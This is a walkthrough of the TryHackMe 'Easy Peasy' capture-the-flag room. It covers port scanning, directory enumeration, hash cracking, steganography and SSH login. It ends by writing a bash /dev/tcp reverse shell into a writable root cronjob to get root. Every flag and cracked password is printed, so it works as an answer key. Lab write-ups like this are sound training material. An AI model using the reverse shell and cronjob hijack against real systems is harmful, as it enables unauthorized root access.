# Easy Peasy — TryHackMe Writeup

**Challenge:** Easy Peasy  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** tryhackme.com/room/easypeasyctf  
**Target OS:** Linux (Ubuntu)  
**Writeup by:** zham  
**Tags:** web  

---

## Description

Practice using tools such as Nmap and GoBuster to locate a hidden directory to get initial access to a vulnerable machine. Then escalate your privileges through a vulnerable cronjob.

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: nmap, gobuster, curl, wget, steghide, stegseek, john, ssh, nc, python3

## All Flags Summary

| Flag | Location | Value |
|---|---|---|
| Flag 1 | /hidden/whatever/ (base64 in HTML) | flag{f1rs7_fl4g} |
| Flag 2 | Port 65524 Apache page HTML comments | flag{1m_s3c0nd_fl4g} |
| Flag 3 | Port 65524 Apache page source | flag{9fdafbd64c47471a8f54cd3fc64cd312} |
| User Flag | /home/boring/user.txt (ROT13) | flag{n0wits33msn0rm4l} |
| Root Flag | /root/.root.txt | flag{63a9f0ea7bb98050796b649e85481845} |

## Attack Chain Summary

```bash
Nmap scan (all ports)
   |
GoBuster port 80 -> /hidden/whatever/ -> base64 -> Flag 1
   |
GoBuster port 65524 -> robots.txt -> special User-Agent
   |
Apache page source -> Flag 2 + Flag 3 + base62 clue
   |
base62 decode -> hidden directory /n0th1ng3ls3m4tt3r
   |
GOST hash -> cracked with easypeasy.txt -> password
   |
stegseek image -> binary encoded SSH password
   |
SSH login (port 6498) -> ROT13 user flag
   |
Writable cronjob running as root -> reverse shell -> root flag
```

## Tools Used

| Tool | Purpose |
|---|---|
| nmap | Port scanning and service detection |
| gobuster | Directory and file enumeration |
| curl | View web page source |
| wget | Download files from web server |
| base64 -d | Decode base64 encoded strings |
| python3 | Decode base62 encoded string |
| john | Crack GOST hash with wordlist |
| stegseek | Extract hidden data from image |
| perl | Decode binary to text |
| ssh | Remote login on port 6498 |
| nc | Netcat listener for reverse shell |

## Key Takeaways

- **Always scan ALL ports** — use nmap -p- --min-rate 5000 to find hidden services on unusual ports
- **Always curl pages** — hidden flags are often in HTML source, not visible in browser
- **Check robots.txt** — it can reveal hidden directories or special User-Agents
- **Try different hash formats** — not all hashes are MD5/SHA256, try GOST, SHA3, etc.
- **Steganography** — images can hide secret data, always try stegseek with a wordlist
- **Binary/ROT13** — flags are often encoded, always try common encoding schemes
- **Check crontab** — writable cronjobs running as root = instant privilege escalation
- **Non-standard ports** — SSH on port 6498 instead of 22 is a common trick

## Step 1: Connect to TryHackMe VPN

I connect to the VPN first and wait for it to complete before doing anything else.

![Terminal session showing the solve](assets/Easy-Peasy/session.png)

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

I wait until I see:

```bash
Initialization Sequence Completed
```

I keep this terminal open and open a new one for the next steps.

## Task 1: Enumeration through Nmap

### Step 2: Scan the Target

I run a full port scan with version detection. I use --min-rate 5000 to speed it up and -p- to make sure I don’t miss anything on non-standard ports.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sudo nmap -sV -p- --min-rate 5000 TARGET_IP
PORT      STATE SERVICE VERSION
80/tcp    open  http    nginx 1.16.1
6498/tcp  open  ssh     OpenSSH 7.6p1
65524/tcp open  http    Apache httpd 2.4.43
```

Three ports open. SSH is hiding on port 6498 instead of the usual 22.

**Answers:** - How many ports are open? 3 - What is the version of nginx? 1.16.1 - What is running on the highest port? Apache

## Task 2: Compromising the Machine

### Step 3: Find Flag 1 using GoBuster (port 80)

I run GoBuster on port 80 to enumerate directories.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/dirb/big.txt
/hidden   (Status: 301)
```

I go deeper and enumerate /hidden.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gobuster dir -u http://TARGET_IP/hidden -w /usr/share/wordlists/dirb/big.txt
/whatever (Status: 301)
```

I curl the page to check the source.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://TARGET_IP/hidden/whatever/
<p hidden>ZmxhZ3tmMXJzN19mbDRnfQ==</p>
```

I spot a base64 string hidden in the HTML. I decode it.

![The flag in the terminal output](assets/Easy-Peasy/flag.png)

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "ZmxhZ3tmMXJzN19mbDRnfQ==" | base64 -d
flag{f1rs7_fl4g}
```

**Flag 1:****flag{f1rs7_fl4g}**

### Step 4: Find Flag 2 (port 65524)

I run GoBuster on the Apache server running on port 65524.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gobuster dir -u http://TARGET_IP:65524 -w /usr/share/wordlists/dirb/common.txt
/robots.txt  (Status: 200)
/index.html  (Status: 200)
```

I curl the Apache page and check the source for hidden content.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://TARGET_IP:65524/
```

I find the second flag hidden in the HTML comments section.

```bash
flag{1m_s3c0nd_fl4g}
```

I also note two hidden clues in the page:

```bash
<p hidden>its encoded with ba....:ObsJmP173N2X6dOrAgEAL0Vu</p>
```

**Flag 2:****flag{1m_s3c0nd_fl4g}**

### Step 5: Find the Hidden Directory

The clue its encoded with ba....:ObsJmP173N2X6dOrAgEAL0Vu hints at **base62** encoding. I write a small Python script to decode it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nano /tmp/b62.py
```

I type the following inside nano using Tab for indentation.

```bash
import string
c = string.digits + string.ascii_uppercase + string.ascii_lowercase
s = 'ObsJmP173N2X6dOrAgEAL0Vu'
n = 0
for x in s:
    n = n * 62 + c.index(x)
h = hex(n)[2:]
if len(h) % 2: h = '0' + h
print(bytes.fromhex(h).decode())
```

I save with Ctrl+O, press Enter to confirm, then Ctrl+X to exit. I run it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ python3 /tmp/b62.py
/n0th1ng3ls3m4tt3r
```

**Hidden Directory:****/n0th1ng3ls3m4tt3r**

### Step 6: Find Flag 3

The flag was already visible in the Apache page source when I curled port 65524 earlier. I look again for it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://TARGET_IP:65524/
```

I find this line in the output.

```bash
Fl4g 3 : flag{9fdafbd64c47471a8f54cd3fc64cd312}
```

**Flag 3:****flag{9fd****afbd64c47471a8f54cd3fc64cd312}**

### Step 7: Crack the Hash

I visit the hidden directory to see what is there.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://TARGET_IP:65524/n0th1ng3ls3m4tt3r/
<p>940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81</p>
```

I save the hash to a file and crack it. The hint says GOST format — not SHA256 even though they look similar.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81" > /tmp/hash.txt
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ john --format=gost --wordlist=easypeasy_1596838725703.txt /tmp/hash.txt
mypasswordforthatjob
```

**Password:****mypasswordforthatjob**

### Step 8: Extract SSH Credentials from Image

I download the image from the hidden directory.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ wget http://TARGET_IP:65524/n0th1ng3ls3m4tt3r/binarycodepixabay.jpg
```

I use stegseek to extract hidden data from the image using the wordlist.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ stegseek binarycodepixabay.jpg easypeasy_1596838725703.txt
[i] Found passphrase: "mypasswordforthatjob"
[i] Original filename: "secrettext.txt"
[i] Extracting to "binarycodepixabay.jpg.out"
```

I read the extracted file.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ cat binarycodepixabay.jpg.out
username:boring
password:
01101001 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001
```

I decode the binary password.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "01101001 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001" | tr -d ' ' | perl -lpe '$_=pack"B*",$_'
iconvertedmypasswordtobinary
```

**SSH Credentials:** - Username: boring - Password: iconvertedmypasswordtobinary

### Step 9: Login via SSH and Get User Flag

SSH is on port **6498**, not the default 22. I connect with it.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ssh boring@TARGET_IP -p 6498
```

I enter the password iconvertedmypasswordtobinary when prompted. Then I read the user flag.

```bash
boring@easypeasy:~$ cat ~/user.txt
synt{a0jvgf33zfa0ez4y}
```

This is ROT13 encoded. I decode it.

```bash
boring@easypeasy:~$ echo "synt{a0jvgf33zfa0ez4y}" | tr 'a-zA-Z' 'n-za-mN-ZA-M'
flag{n0wits33msn0rm4l}
```

**User Flag:****flag{n0wits33msn0rm4l}**

### Step 10: Privilege Escalation via Cronjob

I check the crontab for running jobs.

```bash
boring@easypeasy:~$ cat /etc/crontab
* * * * * root cd /var/www/ && sudo bash .mysecretcronjob.sh
```

Root runs .mysecretcronjob.sh every minute and I can write to it. I get my Kali IP first by running this in a new Kali terminal.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ip addr show tun0 | grep inet
```

I add a reverse shell to the cronjob script from inside the SSH session.

```bash
boring@easypeasy:~$ echo "bash -i >& /dev/tcp/YOUR_KALI_IP/4444 0>&1" > /var/www/.mysecretcronjob.sh
```

I set up a netcat listener in a new Kali terminal.

```bash
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nc -lvnp 4444
```

I wait about one minute for the cronjob to execute. I get a root shell back on my listener. I read the root flag.

```bash
root@easypeasy:~# cat /root/.root.txt
flag{63a9f0ea7bb98050796b649e85481845}
```

**Root Flag:****flag{63a9f0ea7bb98050796b649e85481845}**
